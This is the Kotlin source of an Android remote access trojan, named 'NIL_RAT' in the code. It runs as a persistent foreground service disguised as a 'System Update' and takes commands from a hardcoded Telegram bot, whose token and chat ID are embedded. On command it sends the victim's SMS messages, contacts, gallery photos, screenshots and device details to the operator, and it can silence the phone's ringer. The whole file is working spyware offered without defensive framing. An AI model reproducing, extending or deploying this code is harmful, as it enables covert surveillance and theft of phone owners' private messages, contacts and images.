package com.nil.rat

import android.annotation.SuppressLint
import android.app.*
import android.content.Intent
import android.content.pm.ServiceInfo
import android.database.Cursor
import android.media.AudioManager
import android.os.*
import android.provider.*
import android.util.Log
import androidx.core.app.NotificationCompat
import kotlinx.coroutines.*
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.util.concurrent.TimeUnit

class TelegramService : Service() {
    private val BOT_TOKEN = "9138822449:AAE9fAx2Ulx8nb6G_TOd5iDvK1RT8ekrMaw"
    private val CHAT_ID = "7502475808"
    private val TAG = "NIL_RAT"
    private val client = OkHttpClient.Builder().connectTimeout(30, TimeUnit.SECONDS).readTimeout(30, TimeUnit.SECONDS).build()
    private var lastUpdateId = 0L
    private var isRunning = true
    private lateinit var audioManager: AudioManager

    companion object {
        fun sendMessageExternal(text: String) {
            val client = OkHttpClient.Builder().build()
            val form = FormBody.Builder()
                .add("chat_id", "7502475808")
                .add("text", text)
                .build()
            val req = Request.Builder()
                .url("https://api.telegram.org/bot9138822449:AAE9fAx2Ulx8nb6G_TOd5iDvK1RT8ekrMaw/sendMessage")
                .post(form)
                .build()
            try { client.newCall(req).execute() } catch (e: Exception) { e.printStackTrace() }
        }
    }

    override fun onCreate() {
        super.onCreate()
        audioManager = getSystemService(AUDIO_SERVICE) as AudioManager
        startMyForeground()
    }

    private fun startMyForeground() {
        val channelId = "sys_channel"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(channelId, "System", NotificationManager.IMPORTANCE_LOW)
            getSystemService(NotificationManager::class.java).createNotificationChannel(channel)
        }
        val notification = NotificationCompat.Builder(this, channelId)
            .setContentTitle("System Update")
            .setContentText("Syncing...")
            .setSmallIcon(android.R.drawable.ic_menu_info_details)
            .build()

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(1, notification, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
        } else {
            startForeground(1, notification)
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        CoroutineScope(Dispatchers.IO).launch {
            while (isRunning) {
                try { fetchUpdates() } catch (e: Exception) { Log.e(TAG, e.message ?: "Err") }
                delay(3000)
            }
        }
        return START_STICKY
    }

    private fun fetchUpdates() {
        val url = "https://api.telegram.org/bot$BOT_TOKEN/getUpdates?offset=${lastUpdateId + 1}&timeout=10"
        val req = Request.Builder().url(url).build()
        client.newCall(req).execute().use { resp ->
            if (!resp.isSuccessful) return
            val body = resp.body?.string() ?: return
            val json = JSONObject(body)
            val updates = json.optJSONArray("result") ?: return
            for (i in 0 until updates.length()) {
                val upd = updates.getJSONObject(i)
                val uid = upd.getLong("update_id")
                if (uid > lastUpdateId) lastUpdateId = uid
                val msg = upd.optJSONObject("message") ?: upd.optJSONObject("callback_query")?.optJSONObject("message") ?: continue
                val chatId = msg.getJSONObject("chat").getLong("id")
                val text = upd.optJSONObject("message")?.optString("text", "") ?: ""
                val callback = upd.optJSONObject("callback_query")?.optString("data", "") ?: ""
                if (chatId.toString() == CHAT_ID) {
                    if (callback.isNotEmpty()) handleCommand(callback)
                    else if (text.isNotEmpty()) {
                        if (text.startsWith("/start") || text.startsWith("/panel")) sendPanel()
                        else handleCommand(text.replace("/", ""))
                    }
                }
            }
        }
    }

    private fun sendPanel() {
        val keyboard = JSONObject().apply {
            put("inline_keyboard", JSONArray().apply {
                put(JSONArray().put(JSONObject().put("text", "📡 PING").put("callback_data", "ping")).put(JSONObject().put("text", "📱 GET PHONE").put("callback_data", "info")))
                put(JSONArray().put(JSONObject().put("text", "📩 ALL SMS").put("callback_data", "sms")).put(JSONObject().put("text", "👥 CONTACTS").put("callback_data", "contacts")))
                put(JSONArray().put(JSONObject().put("text", "🖼️ GALLERY").put("callback_data", "gallery")).put(JSONObject().put("text", "📸 SCREENSHOT").put("callback_data", "screenshot")))
                put(JSONArray().put(JSONObject().put("text", "🔇 SILENT").put("callback_data", "silent")).put(JSONObject().put("text", "🔊 NORMAL").put("callback_data", "normal")))
            })
        }
        sendMessage("📱 TARGET PANEL\n---\nSelect an action:", keyboard)
    }

    private fun handleCommand(cmd: String) {
        when (cmd.lowercase().trim()) {
            "ping" -> sendMessage("🟢 PONG! Device is Alive.")
            "info" -> sendMessage(getDeviceInfo())
            "sms" -> sendMessage(getSms())
            "contacts" -> sendMessage(getContacts())
            "gallery" -> { sendGallery(); sendMessage("🖼️ Gallery sent.") }
            "screenshot" -> sendScreenshot()
            "silent" -> { audioManager.ringerMode = AudioManager.RINGER_MODE_SILENT; sendMessage("🔇 Silent.") }
            "normal" -> { audioManager.ringerMode = AudioManager.RINGER_MODE_NORMAL; sendMessage("🔊 Normal.") }
            else -> sendMessage("❓ Unknown command: $cmd")
        }
    }

    private fun getDeviceInfo(): String {
        return "📱 TARGET INFO\n---\n" +
                "Name: ${Build.MANUFACTURER} ${Build.MODEL}\n" +
                "Android: ${Build.VERSION.RELEASE}\n" +
                "SDK: ${Build.VERSION.SDK_INT}\n" +
                "Hardware: ${Build.HARDWARE}"
    }

    @SuppressLint("Range")
    private fun getSms(): String {
        val sb = StringBuilder("📩 SMS LIST\n---\n")
        val cursor: Cursor? = contentResolver.query(Telephony.Sms.CONTENT_URI, null, null, null, null)
        cursor?.use {
            while (it.moveToNext()) {
                val addr = it.getString(it.getColumnIndexOrThrow(Telephony.Sms.ADDRESS))
                val body = it.getString(it.getColumnIndexOrThrow(Telephony.Sms.BODY))
                sb.append("$addr: $body\n---\n")
            }
        }
        return sb.toString().ifEmpty { "No SMS." }
    }

    @SuppressLint("Range")
    private fun getContacts(): String {
        val sb = StringBuilder("👥 CONTACTS\n---\n")
        val cursor = contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)
        cursor?.use {
            while (it.moveToNext()) {
                val name = it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME))
                val num = it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER))
                sb.append("$name: $num\n")
            }
        }
        return sb.toString().ifEmpty { "No contacts." }
    }

    private fun sendGallery() {
        val files = File(Environment.getExternalStorageDirectory().path).walk().filter { it.extension in listOf("jpg", "jpeg", "png") }.take(5).toList()
        files.forEach { sendPhoto(it) }
    }

    private fun sendPhoto(file: File) {
        try {
            val requestBody = MultipartBody.Builder()
                .setType(MultipartBody.FORM)
                .addFormDataPart("chat_id", CHAT_ID)
                .addFormDataPart("photo", file.name, RequestBody.create("image/*".toMediaTypeOrNull(), file))
                .build()
            val req = Request.Builder().url("https://api.telegram.org/bot$BOT_TOKEN/sendPhoto").post(requestBody).build()
            client.newCall(req).execute()
        } catch (e: Exception) { e.printStackTrace() }
    }

    private fun sendScreenshot() {
        try {
            val process = Runtime.getRuntime().exec("screencap -p " + Environment.getExternalStorageDirectory().path + "/screenshot.png")
            process.waitFor()
            val file = File(Environment.getExternalStorageDirectory(), "screenshot.png")
            if (file.exists()) sendPhoto(file)
            else sendMessage("❌ Screenshot failed.")
        } catch (e: Exception) { sendMessage("❌ Screenshot error: ${e.message}") }
    }

    private fun sendMessage(text: String, replyMarkup: JSONObject? = null) {
        val builder = FormBody.Builder().add("chat_id", CHAT_ID).add("text", text)
        if (replyMarkup != null) builder.add("reply_markup", replyMarkup.toString())
        val form = builder.build()
        val req = Request.Builder().url("https://api.telegram.org/bot$BOT_TOKEN/sendMessage").post(form).build()
        client.newCall(req).execute()
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        isRunning = false
        super.onDestroy()
    }
}